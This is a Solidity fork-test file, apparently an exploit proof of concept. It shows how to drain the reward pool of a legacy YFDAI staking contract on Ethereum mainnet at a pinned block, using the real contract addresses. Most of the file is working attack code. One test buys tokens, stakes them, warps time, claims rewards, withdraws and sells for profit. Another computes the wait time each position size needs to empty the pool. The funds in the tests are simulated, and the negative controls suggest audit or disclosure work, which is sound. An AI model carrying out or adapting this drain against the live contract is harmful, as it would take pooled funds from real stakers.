// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// Minimal cheatcode interface (no forge-std dependency).
interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function deal(address who, uint256 newBalance) external;
    function prank(address msgSender) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
    function warp(uint256 newTimestamp) external;
    function snapshot() external returns (uint256);
    function revertTo(uint256 snapshotId) external returns (bool);
    function roll(uint256 newHeight) external;
    function envString(string calldata name) external view returns (string memory);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IUniV2 {
    function getAmountsIn(uint256 amountOut, address[] calldata path) external view returns (uint256[] memory);
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory);
    function swapETHForExactTokens(uint256 amountOut, address[] calldata path, address to, uint256 deadline)
        external payable returns (uint256[] memory);
    function swapExactTokensForETH(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline)
        external returns (uint256[] memory);
}

interface IOldStaking {
    function deposit(uint256) external;
    function withdraw(uint256) external;
    function claimDivs() external;
    function getPendingDivs(address) external view returns (uint256);
    function depositedTokens(address) external view returns (uint256);
    function stakingTime(address) external view returns (uint256);
    function getNumberOfHolders() external view returns (uint256);
    function getStakingAndDaoAmount() external view returns (uint256);
    function transferAnyERC20Tokens(address, address, uint256) external;
}

interface IAggregator {
    function latestRoundData() external view returns (uint80, int256, uint256, uint256, uint80);
}

/// EX-67 — YFDAI legacy staking reward-pool drain, pinned fork tests at block 26,682,540.
/// No test funds are real; vm.deal only. Proves the mechanism and independent negative controls.
contract Ex67YfdaiForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant YFDAI = 0xf4CD3d3Fda8d7Fd6C5a500203e38640A70Bf9577;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant OLD = 0xbeB955A0Af41C6553221DAeC9c9BeB9B7Ec216D9;
    address constant OWNER = 0xf29b6cfD7019df58267fBcBa3c0915F66bACa08e;
    address constant FEED = 0x5f4eC3Df9cbd43714FE2740f5E3616155c5b8419;
    address constant ATTACKER = address(0xA77ACCE5);
    uint256 constant PIN = 26682540;

    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);

    function _fork() internal {
        vm.createSelectFork(vm.envString("FORK_URL"), PIN);
    }

    function _paths() internal pure returns (address[] memory buyPath, address[] memory sellPath) {
        buyPath = new address[](2);
        buyPath[0] = WETH;
        buyPath[1] = YFDAI;
        sellPath = new address[](2);
        sellPath[0] = YFDAI;
        sellPath[1] = WETH;
    }

    /// Full dossier-style cycle: buy 61 YFDAI, deposit, wait 30 days, claim, withdraw, sell.
    function test_live_30d_cycle() public {
        _fork();
        (, int256 ethUsd,,,) = IAggregator(FEED).latestRoundData();
        emit log_named_uint("block", block.number);
        emit log_named_uint("timestamp", block.timestamp);
        emit log_named_int("eth_usd_1e8", ethUsd);
        emit log_named_uint("old_balance_before", IERC20(YFDAI).balanceOf(OLD));
        emit log_named_uint("old_holders", IOldStaking(OLD).getNumberOfHolders());

        uint256 stakeAmt = 61 ether;
        (address[] memory buyPath, address[] memory sellPath) = _paths();
        uint256[] memory ins = IUniV2(ROUTER).getAmountsIn(stakeAmt, buyPath);
        uint256 wethIn = ins[0];

        vm.deal(ATTACKER, 10 ether);
        vm.prank(ATTACKER);
        IUniV2(ROUTER).swapETHForExactTokens{value: wethIn}(stakeAmt, buyPath, ATTACKER, block.timestamp);
        require(IERC20(YFDAI).balanceOf(ATTACKER) == stakeAmt, "buy failed");

        vm.startPrank(ATTACKER);
        IERC20(YFDAI).approve(OLD, type(uint256).max);
        IOldStaking(OLD).deposit(stakeAmt);
        vm.stopPrank();
        uint256 credited = IOldStaking(OLD).depositedTokens(ATTACKER);
        require(credited == 60085000000000000000, "credited mismatch");

        uint256 balBeforeClaim = IERC20(YFDAI).balanceOf(OLD);
        vm.warp(block.timestamp + 30 days);
        uint256 pending = IOldStaking(OLD).getPendingDivs(ATTACKER);

        vm.startPrank(ATTACKER);
        IOldStaking(OLD).claimDivs();
        IOldStaking(OLD).withdraw(credited);
        uint256 yAfter = IERC20(YFDAI).balanceOf(ATTACKER);
        IERC20(YFDAI).approve(ROUTER, type(uint256).max);
        IUniV2(ROUTER).swapExactTokensForETH(yAfter, 0, sellPath, ATTACKER, block.timestamp);
        vm.stopPrank();

        uint256 balAfter = IERC20(YFDAI).balanceOf(OLD);
        uint256 finalEth = ATTACKER.balance;
        emit log_named_uint("pending_YFDAI", pending);
        emit log_named_uint("YFDAI_after_withdraw", yAfter);
        emit log_named_uint("old_balance_before_claim", balBeforeClaim);
        emit log_named_uint("old_balance_after", balAfter);
        emit log_named_uint("attacker_eth_final", finalEth);
        emit log_named_uint("profit_wei", finalEth - 10 ether);
        require(finalEth > 10 ether, "no profit");
        require(balAfter < balBeforeClaim, "legacy balance not drained");
    }

    /// Grid: each size waits just long enough for pending == legacy balance L, then drains.
    function test_grid_wait_for_legacy() public {
        _fork();
        uint256 snap = vm.snapshot();
        uint256 L = IERC20(YFDAI).balanceOf(OLD);
        (, int256 ethUsd,,,) = IAggregator(FEED).latestRoundData();
        emit log_named_uint("eth_usd_1e8", uint256(ethUsd));
        emit log_named_uint("legacy_YFDAI", L);
        uint256[9] memory sizes = [uint256(1 ether), 5 ether, 10 ether, 20 ether, 30 ether, 50 ether, 61 ether, 80 ether, 100 ether];

        for (uint256 i = 0; i < sizes.length; i++) {
            vm.revertTo(snap);
            uint256 S = sizes[i];
            (address[] memory buyPath, address[] memory sellPath) = _paths();
            uint256 wethIn = IUniV2(ROUTER).getAmountsIn(S, buyPath)[0];
            vm.deal(ATTACKER, 10 ether);
            vm.prank(ATTACKER);
            IUniV2(ROUTER).swapETHForExactTokens{value: wethIn}(S, buyPath, ATTACKER, block.timestamp);
            vm.startPrank(ATTACKER);
            IERC20(YFDAI).approve(OLD, type(uint256).max);
            IOldStaking(OLD).deposit(S);
            vm.stopPrank();
            uint256 credited = IOldStaking(OLD).depositedTokens(ATTACKER);
            // dt so pending >= L: L * 365d * 10000 / (credited * 7200)
            uint256 waitSec = (L * 365 days * 10000) / (credited * 7200);
            vm.warp(block.timestamp + waitSec);
            vm.startPrank(ATTACKER);
            IOldStaking(OLD).claimDivs();
            IOldStaking(OLD).withdraw(credited);
            uint256 yBal = IERC20(YFDAI).balanceOf(ATTACKER);
            IERC20(YFDAI).approve(ROUTER, type(uint256).max);
            IUniV2(ROUTER).swapExactTokensForETH(yBal, 0, sellPath, ATTACKER, block.timestamp);
            vm.stopPrank();
            uint256 finalEth = ATTACKER.balance;
            emit log_named_uint("grid_size_wei", S);
            emit log_named_uint("grid_wait_seconds", waitSec);
            emit log_named_int("grid_net_eth_wei", int256(finalEth) - 10 ether);
            emit log_named_uint("grid_contract_left", IERC20(YFDAI).balanceOf(OLD));
        }
    }

    /// Independent negative controls.
    function test_negative_controls() public {
        _fork();
        uint256 snap = vm.snapshot();
        (address[] memory buyPath, address[] memory sellPath) = _paths();

        // NC1: no-staking round-trip loses Uniswap fees/slippage.
        uint256 S = 61 ether;
        uint256 wethIn = IUniV2(ROUTER).getAmountsIn(S, buyPath)[0];
        vm.deal(ATTACKER, 10 ether);
        vm.prank(ATTACKER);
        IUniV2(ROUTER).swapETHForExactTokens{value: wethIn}(S, buyPath, ATTACKER, block.timestamp);
        vm.startPrank(ATTACKER);
        IERC20(YFDAI).approve(ROUTER, type(uint256).max);
        IUniV2(ROUTER).swapExactTokensForETH(S, 0, sellPath, ATTACKER, block.timestamp);
        vm.stopPrank();
        emit log_named_int("nc_no_stake_roundtrip_eth_delta", int256(ATTACKER.balance) - 10 ether);
        require(ATTACKER.balance < 10 ether, "NC1 expected loss");

        // NC2: cliff enforcement - withdraw after 1h reverts.
        vm.revertTo(snap);
        vm.deal(ATTACKER, 10 ether);
        vm.prank(ATTACKER);
        IUniV2(ROUTER).swapETHForExactTokens{value: wethIn}(S, buyPath, ATTACKER, block.timestamp);
        vm.startPrank(ATTACKER);
        IERC20(YFDAI).approve(OLD, type(uint256).max);
        IOldStaking(OLD).deposit(S);
        vm.warp(block.timestamp + 1 hours);
        (bool ok,) = OLD.call(abi.encodeWithSignature("withdraw(uint256)", uint256(60085000000000000000)));
        vm.stopPrank();
        emit log_named_uint("nc_early_withdraw_success", ok ? 1 : 0);
        require(!ok, "NC2 early withdraw must revert");

        // NC3: owner sweep of YFDAI reverts because getStakingAndDaoAmount()==0.
        uint256 daoAmt = IOldStaking(OLD).getStakingAndDaoAmount();
        emit log_named_uint("nc_stakingDaoAmount", daoAmt);
        vm.prank(OWNER);
        (bool ok2,) = OLD.call(abi.encodeWithSignature("transferAnyERC20Tokens(address,address,uint256)", YFDAI, OWNER, 1 ether));
        emit log_named_uint("nc_owner_sweep_success", ok2 ? 1 : 0);
        require(!ok2, "NC3 owner sweep must revert");

        // NC4: at 3 days (past cliff, before fee break-even) the cycle is loss-making.
        vm.revertTo(snap);
        vm.deal(ATTACKER, 10 ether);
        vm.prank(ATTACKER);
        IUniV2(ROUTER).swapETHForExactTokens{value: wethIn}(S, buyPath, ATTACKER, block.timestamp);
        vm.startPrank(ATTACKER);
        IERC20(YFDAI).approve(OLD, type(uint256).max);
        IOldStaking(OLD).deposit(S);
        vm.stopPrank();
        vm.warp(block.timestamp + 3 days + 1);
        vm.startPrank(ATTACKER);
        IOldStaking(OLD).claimDivs();
        IOldStaking(OLD).withdraw(uint256(60085000000000000000));
        IERC20(YFDAI).approve(ROUTER, type(uint256).max);
        IUniV2(ROUTER).swapExactTokensForETH(IERC20(YFDAI).balanceOf(ATTACKER), 0, sellPath, ATTACKER, block.timestamp);
        vm.stopPrank();
        emit log_named_int("nc_3day_net_eth_delta", int256(ATTACKER.balance) - 10 ether);
        require(ATTACKER.balance < 10 ether, "NC4 expected loss at 3 days");
    }
}
